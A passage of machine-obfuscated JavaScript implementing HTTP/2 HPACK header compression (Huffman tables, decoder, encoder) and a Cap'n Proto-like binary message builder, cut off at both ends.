            a0dc(0x7f4),
            ''
        ],
        [
            a0dc(0x8f7),
            ''
        ],
        [
            'expires',
            ''
        ],
        [
            'from',
            ''
        ],
        [
            a0dc(0x995),
            ''
        ],
        [
            a0dc(0x343),
            ''
        ],
        [
            a0dc(0xfae),
            ''
        ],
        [
            a0dc(0xe60),
            ''
        ],
        [
            'if-range',
            ''
        ],
        [
            a0dc(0x928),
            ''
        ],
        [
            'last-modified',
            ''
        ],
        [
            a0dc(0xd66),
            ''
        ],
        [
            a0dc(0xa30),
            ''
        ],
        [
            a0dc(0x94b),
            ''
        ],
        [
            a0dc(0x1ff),
            ''
        ],
        [
            'proxy-authorization',
            ''
        ],
        [
            a0dc(0x744),
            ''
        ],
        [
            'referer',
            ''
        ],
        [
            'refresh',
            ''
        ],
        [
            'retry-after',
            ''
        ],
        [
            a0dc(0x7da),
            ''
        ],
        [
            a0dc(0x1de),
            ''
        ],
        [
            a0dc(0xfa1),
            ''
        ],
        [
            'transfer-encoding',
            ''
        ],
        [
            'user-agent',
            ''
        ],
        [
            a0dc(0x10d6),
            ''
        ],
        [
            'via',
            ''
        ],
        [
            a0dc(0xe3c),
            ''
        ]
    ], a0b8 = [
        0x1ff8,
        0x7fffd8,
        0xfffffe2,
        0xfffffe3,
        0xfffffe4,
        0xfffffe5,
        0xfffffe6,
        0xfffffe7,
        0xfffffe8,
        0xffffea,
        0x3ffffffc,
        0xfffffe9,
        0xfffffea,
        0x3ffffffd,
        0xfffffeb,
        0xfffffec,
        0xfffffed,
        0xfffffee,
        0xfffffef,
        0xffffff0,
        0xffffff1,
        0xffffff2,
        0x3ffffffe,
        0xffffff3,
        0xffffff4,
        0xffffff5,
        0xffffff6,
        0xffffff7,
        0xffffff8,
        0xffffff9,
        0xffffffa,
        0xffffffb,
        0x14,
        0x3f8,
        0x3f9,
        0xffa,
        0x1ff9,
        0x15,
        0xf8,
        0x7fa,
        0x3fa,
        0x3fb,
        0xf9,
        0x7fb,
        0xfa,
        0x16,
        0x17,
        0x18,
        0x0,
        0x1,
        0x2,
        0x19,
        0x1a,
        0x1b,
        0x1c,
        0x1d,
        0x1e,
        0x1f,
        0x5c,
        0xfb,
        0x7ffc,
        0x20,
        0xffb,
        0x3fc,
        0x1ffa,
        0x21,
        0x5d,
        0x5e,
        0x5f,
        0x60,
        0x61,
        0x62,
        0x63,
        0x64,
        0x65,
        0x66,
        0x67,
        0x68,
        0x69,
        0x6a,
        0x6b,
        0x6c,
        0x6d,
        0x6e,
        0x6f,
        0x70,
        0x71,
        0x72,
        0xfc,
        0x73,
        0xfd,
        0x1ffb,
        0x7fff0,
        0x1ffc,
        0x3ffc,
        0x22,
        0x7ffd,
        0x3,
        0x23,
        0x4,
        0x24,
        0x5,
        0x25,
        0x26,
        0x27,
        0x6,
        0x74,
        0x75,
        0x28,
        0x29,
        0x2a,
        0x7,
        0x2b,
        0x76,
        0x2c,
        0x8,
        0x9,
        0x2d,
        0x77,
        0x78,
        0x79,
        0x7a,
        0x7b,
        0x7ffe,
        0x7fc,
        0x3ffd,
        0x1ffd,
        0xffffffc,
        0xfffe6,
        0x3fffd2,
        0xfffe7,
        0xfffe8,
        0x3fffd3,
        0x3fffd4,
        0x3fffd5,
        0x7fffd9,
        0x3fffd6,
        0x7fffda,
        0x7fffdb,
        0x7fffdc,
        0x7fffdd,
        0x7fffde,
        0xffffeb,
        0x7fffdf,
        0xffffec,
        0xffffed,
        0x3fffd7,
        0x7fffe0,
        0xffffee,
        0x7fffe1,
        0x7fffe2,
        0x7fffe3,
        0x7fffe4,
        0x1fffdc,
        0x3fffd8,
        0x7fffe5,
        0x3fffd9,
        0x7fffe6,
        0x7fffe7,
        0xffffef,
        0x3fffda,
        0x1fffdd,
        0xfffe9,
        0x3fffdb,
        0x3fffdc,
        0x7fffe8,
        0x7fffe9,
        0x1fffde,
        0x7fffea,
        0x3fffdd,
        0x3fffde,
        0xfffff0,
        0x1fffdf,
        0x3fffdf,
        0x7fffeb,
        0x7fffec,
        0x1fffe0,
        0x1fffe1,
        0x3fffe0,
        0x1fffe2,
        0x7fffed,
        0x3fffe1,
        0x7fffee,
        0x7fffef,
        0xfffea,
        0x3fffe2,
        0x3fffe3,
        0x3fffe4,
        0x7ffff0,
        0x3fffe5,
        0x3fffe6,
        0x7ffff1,
        0x3ffffe0,
        0x3ffffe1,
        0xfffeb,
        0x7fff1,
        0x3fffe7,
        0x7ffff2,
        0x3fffe8,
        0x1ffffec,
        0x3ffffe2,
        0x3ffffe3,
        0x3ffffe4,
        0x7ffffde,
        0x7ffffdf,
        0x3ffffe5,
        0xfffff1,
        0x1ffffed,
        0x7fff2,
        0x1fffe3,
        0x3ffffe6,
        0x7ffffe0,
        0x7ffffe1,
        0x3ffffe7,
        0x7ffffe2,
        0xfffff2,
        0x1fffe4,
        0x1fffe5,
        0x3ffffe8,
        0x3ffffe9,
        0xffffffd,
        0x7ffffe3,
        0x7ffffe4,
        0x7ffffe5,
        0xfffec,
        0xfffff3,
        0xfffed,
        0x1fffe6,
        0x3fffe9,
        0x1fffe7,
        0x1fffe8,
        0x7ffff3,
        0x3fffea,
        0x3fffeb,
        0x1ffffee,
        0x1ffffef,
        0xfffff4,
        0xfffff5,
        0x3ffffea,
        0x7ffff4,
        0x3ffffeb,
        0x7ffffe6,
        0x3ffffec,
        0x3ffffed,
        0x7ffffe7,
        0x7ffffe8,
        0x7ffffe9,
        0x7ffffea,
        0x7ffffeb,
        0xffffffe,
        0x7ffffec,
        0x7ffffed,
        0x7ffffee,
        0x7ffffef,
        0x7fffff0,
        0x3ffffee,
        0x3fffffff
    ], a0b9 = [
        0xd,
        0x17,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x18,
        0x1e,
        0x1c,
        0x1c,
        0x1e,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1e,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x1c,
        0x6,
        0xa,
        0xa,
        0xc,
        0xd,
        0x6,
        0x8,
        0xb,
        0xa,
        0xa,
        0x8,
        0xb,
        0x8,
        0x6,
        0x6,
        0x6,
        0x5,
        0x5,
        0x5,
        0x6,
        0x6,
        0x6,
        0x6,
        0x6,
        0x6,
        0x6,
        0x7,
        0x8,
        0xf,
        0x6,
        0xc,
        0xa,
        0xd,
        0x6,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0x8,
        0x7,
        0x8,
        0xd,
        0x13,
        0xd,
        0xe,
        0x6,
        0xf,
        0x5,
        0x6,
        0x5,
        0x6,
        0x5,
        0x6,
        0x6,
        0x6,
        0x5,
        0x7,
        0x7,
        0x6,
        0x6,
        0x6,
        0x5,
        0x6,
        0x7,
        0x6,
        0x5,
        0x5,
        0x6,
        0x7,
        0x7,
        0x7,
        0x7,
        0x7,
        0xf,
        0xb,
        0xe,
        0xd,
        0x1c,
        0x14,
        0x16,
        0x14,
        0x14,
        0x16,
        0x16,
        0x16,
        0x17,
        0x16,
        0x17,
        0x17,
        0x17,
        0x17,
        0x17,
        0x18,
        0x17,
        0x18,
        0x18,
        0x16,
        0x17,
        0x18,
        0x17,
        0x17,
        0x17,
        0x17,
        0x15,
        0x16,
        0x17,
        0x16,
        0x17,
        0x17,
        0x18,
        0x16,
        0x15,
        0x14,
        0x16,
        0x16,
        0x17,
        0x17,
        0x15,
        0x17,
        0x16,
        0x16,
        0x18,
        0x15,
        0x16,
        0x17,
        0x17,
        0x15,
        0x15,
        0x16,
        0x15,
        0x17,
        0x16,
        0x17,
        0x17,
        0x14,
        0x16,
        0x16,
        0x16,
        0x17,
        0x16,
        0x16,
        0x17,
        0x1a,
        0x1a,
        0x14,
        0x13,
        0x16,
        0x17,
        0x16,
        0x19,
        0x1a,
        0x1a,
        0x1a,
        0x1b,
        0x1b,
        0x1a,
        0x18,
        0x19,
        0x13,
        0x15,
        0x1a,
        0x1b,
        0x1b,
        0x1a,
        0x1b,
        0x18,
        0x15,
        0x15,
        0x1a,
        0x1a,
        0x1c,
        0x1b,
        0x1b,
        0x1b,
        0x14,
        0x18,
        0x14,
        0x15,
        0x16,
        0x15,
        0x15,
        0x17,
        0x16,
        0x16,
        0x19,
        0x19,
        0x18,
        0x18,
        0x1a,
        0x17,
        0x1a,
        0x1b,
        0x1a,
        0x1a,
        0x1b,
        0x1b,
        0x1b,
        0x1b,
        0x1b,
        0x1c,
        0x1b,
        0x1b,
        0x1b,
        0x1b,
        0x1b,
        0x1a,
        0x1e
    ];
function a0ba() {
    const hJ = a0dc, a = {
            'gexFX': function (c, d) {
                return c < d;
            },
            'hUQXV': function (c, d) {
                return c - d;
            },
            'RmbKj': function (c, d) {
                return c >= d;
            },
            'MzLdX': function (c, d) {
                return c & d;
            },
            'WudAK': function (c, d) {
                return c >> d;
            },
            'NRMCO': function (c, d) {
                return c === d;
            },
            'XIIUT': function (c, d) {
                return c + d;
            }
        }, b = [
            null,
            null,
            -0x1,
            0x0
        ];
    for (let c = 0x0; a[hJ(0xdd7)](c, a0b8[hJ(0x77b)]); c++) {
        const d = a0b8[c], f = a0b9[c];
        let g = b;
        for (let h = a[hJ(0x74f)](f, 0x1); a[hJ(0x65f)](h, 0x0); h--) {
            const i = a[hJ(0x978)](a['WudAK'](d, h), 0x1);
            a['NRMCO'](g[i], null) && (g[i] = [
                null,
                null,
                -0x1,
                a['XIIUT'](g[0x3], 0x1)
            ]), g = g[i];
        }
        g[0x2] = c;
    }
    return b;
}
const a0bb = a0ba();
function a0bc(a) {
    const hK = a0dc, b = {
            'ECESD': function (h, i) {
                return h & i;
            },
            'vXgfu': function (h, i) {
                return h >> i;
            },
            'EvDVH': function (h, i) {
                return h | i;
            },
            'NUOUP': function (h, i) {
                return h << i;
            },
            'tErmH': function (h, i) {
                return h === i;
            },
            'ZnLwo': 'invalid\x20HPACK\x20Huffman\x20string',
            'XXJNW': function (h, i) {
                return h >= i;
            },
            'sFXMv': hK(0xea),
            'fbZTU': function (h, i) {
                return h !== i;
            },
            'LdKdf': function (h, i) {
                return h - i;
            },
            'pNGEA': hK(0x35d)
        }, c = [];
    let d = a0bb, f = 0x0, g = 0x0;
    for (const h of a) {
        for (let i = 0x7; i >= 0x0; i--) {
            const j = b['ECESD'](b[hK(0x1008)](h, i), 0x1);
            f = b[hK(0x6d0)](b['NUOUP'](f, 0x1), j), g += 0x1, d = d[j];
            if (b[hK(0xa08)](d, null))
                throw new Error(b['ZnLwo']);
            if (b['XXJNW'](d[0x2], 0x0)) {
                if (b[hK(0xa08)](d[0x2], 0x100))
                    throw new Error(b[hK(0x10a)]);
                c['push'](d[0x2]), d = a0bb, f = 0x0, g = 0x0;
            }
        }
    }
    if (g > 0x7 || b['fbZTU'](f, b[hK(0x385)](b['NUOUP'](0x1, g), 0x1)))
        throw new Error(b[hK(0x363)]);
    return Buffer[hK(0x877)](c);
}
function a0bd(a, b, c) {
    const hL = a0dc, d = {
            'yjfKp': function (j, k) {
                return j >= k;
            },
            'sheHk': hL(0xc2b),
            'Nrakf': function (j, k) {
                return j - k;
            },
            'MBNob': function (j, k) {
                return j << k;
            },
            'OWlex': function (j, k) {
                return j & k;
            },
            'EocEm': function (j, k) {
                return j < k;
            },
            'DiaVZ': function (j, k) {
                return j >= k;
            },
            'ohdtE': function (j, k) {
                return j * k;
            },
            'kCuBh': function (j, k) {
                return j > k;
            }
        };
    if (d[hL(0xb0d)](b, a[hL(0x77b)]))
        throw new Error(d['sheHk']);
    const f = a[b];
    b += 0x1;
    const g = d[hL(0x6dd)](d[hL(0x846)](0x1, c), 0x1);
    let h = d[hL(0x298)](f, g);
    if (d[hL(0x160)](h, g))
        return [
            h,
            b
        ];
    let i = 0x0;
    while (!![]) {
        if (d[hL(0x496)](b, a[hL(0x77b)]))
            throw new Error(d[hL(0x1187)]);
        const j = a[b];
        b += 0x1, h += d[hL(0x2e5)](d[hL(0x298)](j, 0x7f), Math[hL(0x74e)](0x2, i));
        if (d[hL(0x298)](j, 0x80) === 0x0)
            return [
                h,
                b
            ];
        i += 0x7;
        if (d[hL(0x102)](i, 0x1c))
            throw new Error(hL(0x970));
    }
}
function a0be(a, b) {
    const hM = a0dc, c = {
            'MzRwB': hM(0x91f),
            'qxyHn': function (j, k) {
                return j(k);
            },
            'FeGtK': function (j, k) {
                return j & k;
            },
            'oeWUZ': function (j, k, l, m) {
                return j(k, l, m);
            },
            'sbqyK': function (j, k) {
                return j + k;
            },
            'bDIxa': function (j, k) {
                return j > k;
            },
            'TDynh': 'truncated\x20HPACK\x20string\x20data'
        };
    if (b >= a[hM(0x77b)])
        throw new Error(c[hM(0xf45)]);
    const d = c[hM(0x748)](Boolean, c[hM(0xae1)](a[b], 0x80)), [f, g] = c['oeWUZ'](a0bd, a, b, 0x7), h = c['sbqyK'](g, f);
    if (c[hM(0x7ad)](h, a['length']))
        throw new Error(c[hM(0x112)]);
    const i = a[hM(0x1b8)](g, h);
    return [
        d ? c[hM(0x748)](a0bc, i) : i,
        h
    ];
}
class a0bf {
    constructor() {
        const hN = a0dc;
        this[hN(0x20f)] = [], this[hN(0xa73)] = 0x0, this[hN(0xc6)] = 0x1000;
    }
    [a0dc(0x11c)](a) {
        const hO = a0dc, b = {
                'ipYQU': function (d, f) {
                    return d <= f;
                },
                'pBjhE': function (d, f) {
                    return d - f;
                },
                'gCWCr': function (d, f) {
                    return d - f;
                },
                'YfAKz': function (d, f) {
                    return d < f;
                },
                'UDaGO': function (d, f) {
                    return d >= f;
                }
            };
        if (a <= 0x0)
            throw new Error(hO(0x2e2));
        if (b[hO(0x4c3)](a, a0b7[hO(0x77b)]))
            return a0b7[b[hO(0x6b3)](a, 0x1)];
        const c = b[hO(0xaec)](b[hO(0x6b3)](a, a0b7[hO(0x77b)]), 0x1);
        if (b['YfAKz'](c, 0x0) || b[hO(0xa20)](c, this[hO(0x20f)][hO(0x77b)]))
            throw new Error(hO(0x457));
        return this[hO(0x20f)][c];
    }
    [a0dc(0x433)](a, b) {
        const hP = a0dc, c = {
                'wGzZk': function (f, g) {
                    return f + g;
                },
                'YmjzL': function (f, g) {
                    return f + g;
                },
                'pVHEG': 'utf8',
                'cBxaQ': function (f, g) {
                    return f > g;
                },
                'cCqwv': function (f, g) {
                    return f > g;
                }
            }, d = c[hP(0x66c)](c[hP(0x173)](0x20, Buffer[hP(0xcc5)](a, c[hP(0x6ae)])), Buffer[hP(0xcc5)](b, c[hP(0x6ae)]));
        if (c[hP(0xec0)](d, this[hP(0xc6)])) {
            this[hP(0x20f)] = [], this[hP(0xa73)] = 0x0;
            return;
        }
        while (this[hP(0x20f)][hP(0x77b)] > 0x0 && c['cCqwv'](c[hP(0x173)](this['dynamicSize'], d), this[hP(0xc6)])) {
            const [f, g] = this[hP(0x20f)]['pop']();
            this[hP(0xa73)] -= c[hP(0x173)](0x20, Buffer[hP(0xcc5)](f, c[hP(0x6ae)])) + Buffer[hP(0xcc5)](g, c['pVHEG']);
        }
        this['dynamic'][hP(0x72a)]([
            a,
            b
        ]), this[hP(0xa73)] += d;
    }
    [a0dc(0xf67)](a) {
        const hQ = a0dc, b = {
                'aXJhP': function (f, g) {
                    return f < g;
                },
                'jBsGi': function (f, g, h, i) {
                    return f(g, h, i);
                },
                'yjhWD': function (f, g) {
                    return f & g;
                },
                'GqNpR': function (f, g, h) {
                    return f(g, h);
                },
                'KHtuS': 'utf8',
                'nksZQ': function (f, g) {
                    return f & g;
                },
                'gJYis': function (f, g, h, i) {
                    return f(g, h, i);
                },
                'hqvrB': function (f, g) {
                    return f > g;
                },
                'zmtqt': hQ(0x111),
                'UYVgi': function (f, g) {
                    return f > g;
                },
                'vovhg': function (f, g) {
                    return f + g;
                }
            }, c = [];
        let d = 0x0;
        while (b[hQ(0xacc)](d, a[hQ(0x77b)])) {
            const f = a[d];
            if (f & 0x80) {
                let j;
                [j, d] = b[hQ(0xec8)](a0bd, a, d, 0x7), c[hQ(0x685)](this[hQ(0x11c)](j));
                continue;
            }
            if (b[hQ(0x5bf)](f, 0x40)) {
                let k, l;
                [k, d] = b[hQ(0xec8)](a0bd, a, d, 0x6);
                if (k)
                    l = this[hQ(0x11c)](k)[0x0];
                else {
                    let o;
                    [o, d] = b[hQ(0x20d)](a0be, a, d), l = o['toString'](hQ(0xe27))[hQ(0x9f4)]();
                }
                let m;
                [m, d] = a0be(a, d);
                const n = m['toString'](b['KHtuS']);
                this[hQ(0x433)](l, n), c[hQ(0x685)]([
                    l,
                    n
                ]);
                continue;
            }
            if (b['nksZQ'](f, 0x20)) {
                let p;
                [p, d] = b['gJYis'](a0bd, a, d, 0x5);
                if (b[hQ(0x6d5)](p, 0x1000))
                    throw new Error(b[hQ(0xa67)]);
                this[hQ(0xc6)] = p;
                while (b[hQ(0x6d5)](this[hQ(0x20f)][hQ(0x77b)], 0x0) && b[hQ(0x577)](this[hQ(0xa73)], p)) {
                    const [q, r] = this['dynamic'][hQ(0x2a3)]();
                    this[hQ(0xa73)] -= b['vovhg'](b[hQ(0xdb7)](0x20, Buffer[hQ(0xcc5)](q, b[hQ(0x875)])), Buffer[hQ(0xcc5)](r, b[hQ(0x875)]));
                }
                continue;
            }
            let g, h;
            [g, d] = b[hQ(0xa53)](a0bd, a, d, 0x4);
            if (g)
                h = this[hQ(0x11c)](g)[0x0];
            else {
                let s;
                [s, d] = b[hQ(0x20d)](a0be, a, d), h = s[hQ(0x1165)](hQ(0xe27))[hQ(0x9f4)]();
            }
            let i;
            [i, d] = a0be(a, d), c[hQ(0x685)]([
                h,
                i[hQ(0x1165)]('utf8')
            ]);
        }
        return c;
    }
}
function a0bg(a, b, c) {
    const hR = a0dc, d = {
            'FDbjd': function (h, i) {
                return h - i;
            },
            'IxwAK': function (h, i) {
                return h << i;
            },
            'eFNxk': function (h, i) {
                return h < i;
            },
            'gtjJr': function (h, i) {
                return h | i;
            },
            'yKPFj': function (h, i) {
                return h | i;
            },
            'MVNhd': function (h, i) {
                return h >= i;
            },
            'ibFmZ': function (h, i) {
                return h / i;
            }
        }, f = d[hR(0x740)](d['IxwAK'](0x1, b), 0x1);
    if (d[hR(0x84b)](a, f))
        return Buffer[hR(0x877)]([d[hR(0x9e5)](c, a)]);
    const g = [d[hR(0x697)](c, f)];
    a -= f;
    while (d[hR(0xfe0)](a, 0x80)) {
        g['push'](a & 0x7f | 0x80), a = Math['floor'](d['ibFmZ'](a, 0x80));
    }
    return g[hR(0x685)](a), Buffer[hR(0x877)](g);
}
function a0bh(a) {
    const hS = a0dc, b = {
            'KSdVS': 'utf8',
            'fDYmD': function (d, f, g, h) {
                return d(f, g, h);
            }
        }, c = Buffer['from'](a, b['KSdVS']);
    return Buffer[hS(0x10da)]([
        b['fDYmD'](a0bg, c[hS(0x77b)], 0x7, 0x0),
        c
    ]);
}
function a0bi(a) {
    const hT = a0dc, b = {
            'rtWuo': function (d, f) {
                return d === f;
            },
            'qvmLS': hT(0x458),
            'HSsrR': hT(0xbc6),
            'fZxmQ': function (d, f) {
                return d === f;
            },
            'Dnqii': function (d, f) {
                return d === f;
            },
            'bPnZT': function (d, f) {
                return d === f;
            },
            'IQVOc': hT(0xe73),
            'sOlww': function (d, f) {
                return d === f;
            },
            'PvdUV': hT(0x8a9),
            'TvRbN': hT(0xb0e),
            'tkkrw': hT(0x8ad),
            'eEKZn': function (d, f, g, h) {
                return d(f, g, h);
            },
            'pFPgm': function (d, f) {
                return d(f);
            },
            'lEDCv': function (d, f) {
                return d(f);
            }
        }, c = [];
    for (const [d, f] of a) {
        if (b[hT(0xede)](d, hT(0x458)) && b[hT(0xede)](f, '200'))
            c[hT(0x685)](0x88);
        else {
            if (b[hT(0xede)](d, b[hT(0xa65)]) && f === b[hT(0xe42)])
                c[hT(0x685)](0x89);
            else {
                if (b[hT(0xc5d)](d, b[hT(0xa65)]) && b[hT(0xf5a)](f, hT(0xbdb)))
                    c[hT(0x685)](0x8a);
                else {
                    if (d === b[hT(0xa65)] && b['bPnZT'](f, b[hT(0x2e0)]))
                        c[hT(0x685)](0x8b);
                    else {
                        if (b[hT(0xede)](d, hT(0x458)) && b[hT(0x53a)](f, b['PvdUV']))
                            c[hT(0x685)](0x8c);
                        else {
                            if (b[hT(0xede)](d, hT(0x458)) && b[hT(0x53a)](f, b[hT(0xdf1)]))
                                c[hT(0x685)](0x8d);
                            else
                                b['rtWuo'](d, b[hT(0xa65)]) && b['rtWuo'](f, b[hT(0xe90)]) ? c[hT(0x685)](0x8e) : (c[hT(0x685)](...b[hT(0x310)](a0bg, 0x0, 0x4, 0x0)), c['push'](...b[hT(0x420)](a0bh, d)), c[hT(0x685)](...b['lEDCv'](a0bh, f)));
                        }
                    }
                }
            }
        }
    }
    return Buffer[hT(0x877)](c);
}
class a0bj {
    constructor() {
        this['words'] = [];
    }
    [a0dc(0xd72)](a) {
        const hU = a0dc, b = {
                'DwuNS': function (d, f) {
                    return d < f;
                }
            }, c = this['words']['length'];
        for (let d = 0x0; b['DwuNS'](d, a); d++) {
            this[hU(0x87c)]['push'](0x0n);
        }
        return c;
    }
    [a0dc(0x95c)](a, b, c, d) {
        const hV = a0dc, f = {
                'neSNX': function (j, k) {
                    return j - k;
                },
                'EWhHh': function (j, k) {
                    return j - k;
                },
                'TYEKI': function (j, k) {
                    return j << k;
                },
                'rLTXS': function (j, k) {
                    return j(k);
                },
                'yFOuf': function (j, k) {
                    return j | k;
                },
                'mTVDd': function (j, k) {
                    return j & k;
                },
                'NaLWP': function (j, k) {
                    return j | k;
                },
                'qVTnS': function (j, k) {
                    return j << k;
                }
            }, g = f[hV(0x1073)](f['EWhHh'](b, a), 0x1), h = f['TYEKI'](f[hV(0x10c6)](BigInt, g), 0x2n) & 0xfffffffcn, i = f[hV(0xb2b)](f[hV(0x10c6)](BigInt, f['mTVDd'](c, 0xffff)), BigInt(d & 0xffff) << 0x10n);
        this[hV(0x87c)][a] = f[hV(0x851)](h, f[hV(0x6df)](i, 0x20n));
    }
    [a0dc(0xfc0)](a, b, c) {
        const hW = a0dc, d = {
                'ytVUU': function (g, h) {
                    return g << h;
                },
                'HxEgo': function (g, h) {
                    return g(h);
                },
                'pzfnS': function (g, h) {
                    return g & h;
                },
                'MBGuA': function (g, h) {
                    return g << h;
                },
                'YxcUf': function (g, h) {
                    return g & h;
                },
                'zNojn': function (g, h) {
                    return g * h;
                }
            }, f = d[hW(0x103)](0xffn, d[hW(0x95a)](BigInt, b * 0x8));
        this[hW(0x87c)][a] = d[hW(0x114d)](this[hW(0x87c)][a], ~f) | d[hW(0x1a7)](d['HxEgo'](BigInt, d[hW(0x1032)](c, 0xff)), d[hW(0x95a)](BigInt, d[hW(0x4b3)](b, 0x8)));
    }
    ['setU16'](a, b, c) {
        const hX = a0dc, d = {
                'pljZo': function (g, h) {
                    return g << h;
                },
                'YZDWs': function (g, h) {
                    return g(h);
                },
                'Dyhyx': function (g, h) {
                    return g | h;
                },
                'HhvKW': function (g, h) {
                    return g & h;
                },
                'woEFT': function (g, h) {
                    return g << h;
                },
                'RDCwo': function (g, h) {
                    return g(h);
                },
                'sIidc': function (g, h) {
                    return g * h;
                }
            }, f = d[hX(0x182)](0xffffn, d[hX(0xaef)](BigInt, b * 0x8));
        this[hX(0x87c)][a] = d[hX(0x54b)](d[hX(0x3b3)](this[hX(0x87c)][a], ~f), d[hX(0x1108)](d[hX(0xaef)](BigInt, d[hX(0x3b3)](c, 0xffff)), d[hX(0xfdb)](BigInt, d[hX(0x441)](b, 0x8))));
    }
    [a0dc(0xf63)](a, b, c) {
        const hY = a0dc, d = {
                'vCdex': function (g, h) {
                    return g << h;
                },
                'CPzXT': function (g, h) {
                    return g(h);
                },
                'EwvOs': function (g, h) {
                    return g * h;
                },
                'xNSIp': function (g, h) {
                    return g & h;
                },
                'lfzjv': function (g, h) {
                    return g & h;
                }
            }, f = d['vCdex'](0xffffffffn, d[hY(0x876)](BigInt, d[hY(0xa95)](b, 0x8)));
        this[hY(0x87c)][a] = d['xNSIp'](this[hY(0x87c)][a], ~f) | d[hY(0x157)](d[hY(0x876)](BigInt, d[hY(0x573)](c, 0xffffffff)), d[hY(0x876)](BigInt, d['EwvOs'](b, 0x8)));
    }
    [a0dc(0x45a)](a, b) {
        const hZ = a0dc, c = {
                'yYBdy': function (d, f) {
                    return d(f);
                }
            };
        this[hZ(0x87c)][a] = c[hZ(0x4d3)](BigInt, b) & 0xffffffffffffffffn;
    }
    ['writeBytes'](a, b, c = ![]) {
        const i0 = a0dc, d = {
                'Olmwc': function (m, n) {
                    return m === n;
                },
                'EeHRM': i0(0x810),
                'ftRgq': function (m, n) {
                    return m + n;
                },
                'ApujL': function (m, n) {
                    return m / n;
                },
                'zzFtM': function (m, n) {
                    return m < n;
                },
                'tMcdq': function (m, n) {
                    return m + n;
                },
                'wERQU': function (m, n) {
                    return m / n;
                },
                'fWqmY': function (m, n) {
                    return m - n;
                },
                'knaIK': function (m, n) {
                    return m - n;
                },
                'ASkOq': function (m, n) {
                    return m & n;
                },
                'KQVtH': function (m, n) {
                    return m << n;
                },
                'QNcGZ': function (m, n) {
                    return m | n;
                },
                'sdFJT': function (m, n) {
                    return m(n);
                },
                'haoqp': function (m, n) {
                    return m & n;
                },
                'AVNqE': function (m, n) {
                    return m | n;
                }
            }, f = d[i0(0x619)](typeof b, d[i0(0x243)]) ? Buffer[i0(0x877)](b, i0(0xe27)) : b, g = d[i0(0x424)](f[i0(0x77b)], c ? 0x1 : 0x0), h = this['alloc'](Math[i0(0x2fd)](d['ApujL'](g, 0x8)));
        for (let m = 0x0; d[i0(0x825)](m, f[i0(0x77b)]); m++) {
            this[i0(0xfc0)](d[i0(0x583)](h, Math[i0(0xf06)](d[i0(0x1bb)](m, 0x8))), m % 0x8, f[m]);
        }
        const j = d['fWqmY'](d['knaIK'](h, a), 0x1), k = d[i0(0x69d)](d[i0(0x10f5)](BigInt(j), 0x2n) | 0x1n, 0xffffffffn), l = d[i0(0x49b)](0x2n, d[i0(0x10f5)](d[i0(0xf9c)](BigInt, d[i0(0x961)](g, 0x1fffffff)), 0x3n));
        this[i0(0x87c)][a] = d[i0(0x105b)](k, d[i0(0x10f5)](l, 0x20n));
    }
    ['writeTextList'](a, b) {
        const i1 = a0dc, c = {
                'CzKhf': function (g, h) {
                    return g - h;
                },
                'haTXi': function (g, h) {
                    return g & h;
                },
                'ULLyJ': function (g, h) {
                    return g | h;
                },
                'WChuk': function (g, h) {
                    return g << h;
                },
                'QFCtp': function (g, h) {
                    return g(h);
                },
                'EdGsU': function (g, h) {
                    return g << h;
                },
                'LIftG': function (g, h) {
                    return g(h);
                },
                'BWFNR': function (g, h) {
                    return g < h;
                },
                'PflOu': function (g, h) {
                    return g + h;
                }
            };
        if (!b[i1(0x77b)]) {
            this[i1(0x87c)][a] = 0x0n;
            return;
        }
        const d = this['alloc'](b[i1(0x77b)]), f = c[i1(0xb8f)](d - a, 0x1);
        this[i1(0x87c)][a] = c[i1(0x5a4)](c[i1(0xd35)](c['WChuk'](c['QFCtp'](BigInt, f), 0x2n), 0x1n), 0xffffffffn) | c[i1(0xf9e)](0x6n | c['EdGsU'](c[i1(0x119a)](BigInt, b[i1(0x77b)]), 0x3n), 0x20n);
        for (let g = 0x0; c[i1(0xbb)](g, b[i1(0x77b)]); g++) {
            this[i1(0xf34)](c['PflOu'](d, g), b[g], !![]);
        }
    }
    [a0dc(0x81f)](a, b, c, d, f) {
        const i2 = a0dc, g = {
                'izQBJ': function (m, n) {
                    return m + n;
                },
                'xiuzX': function (m, n) {
                    return m - n;
                },
                'jdpkK': function (m, n) {
                    return m | n;
                },
                'ahOaK': function (m, n) {
                    return m << n;
                },
                'kAAYf': function (m, n) {
                    return m(n);
                },
                'RTRGc': function (m, n) {
                    return m | n;
                },
                'LMBtS': function (m, n) {
                    return m * n;
                },
                'hIWAF': function (m, n) {
                    return m(n);
                },
                'ZbdLb': function (m, n) {
                    return m(n);
                },
                'gsHtj': function (m, n) {
                    return m | n;
                },
                'DgBWO': function (m, n) {
                    return m + n;
                },
                'fEyEX': function (m, n) {
                    return m * n;
                }
            }, h = this[i2(0xd72)](0x1), j = g[i2(0x918)](c, d), k = this[i2(0xd72)](b * j), l = g[i2(0x601)](h - a, 0x1);
        this[i2(0x87c)][a] = g['jdpkK'](g[i2(0x14d)](g['kAAYf'](BigInt, l), 0x2n), 0x1n) & 0xffffffffn | g['RTRGc'](g['ahOaK'](g[i2(0x930)](g[i2(0x6be)](BigInt, b), g[i2(0xbaa)](BigInt, j)), 0x3n), 0x7n) << 0x20n, this[i2(0x87c)][h] = g[i2(0xaa4)](g[i2(0x14d)](BigInt(b), 0x2n), g['ahOaK'](BigInt(c), 0x20n)) | g[i2(0x14d)](g['hIWAF'](BigInt, d), 0x30n);
        for (let m = 0x0; m < b; m++) {
            f(m, g[i2(0x10b0)](k, g[i2(0xda0)](m, j)));
        }
    }
    [a0dc(0x5ec)]() {
        const i3 = a0dc, a = {
                'kCPiJ': function (d, f) {
                    return d * f;
                },
                'PeEXL': function (d, f) {
                    return d < f;
                },
                'QOnXn': function (d, f) {
                    return d & f;
                }
            }, b = Buffer[i3(0xd72)](0x8);
        b[i3(0x8d9)](0x0, 0x0), b['writeUInt32LE'](this['words'][i3(0x77b)], 0x4);
        const c = Buffer['alloc'](a[i3(0x1bd)](this[i3(0x87c)][i3(0x77b)], 0x8));
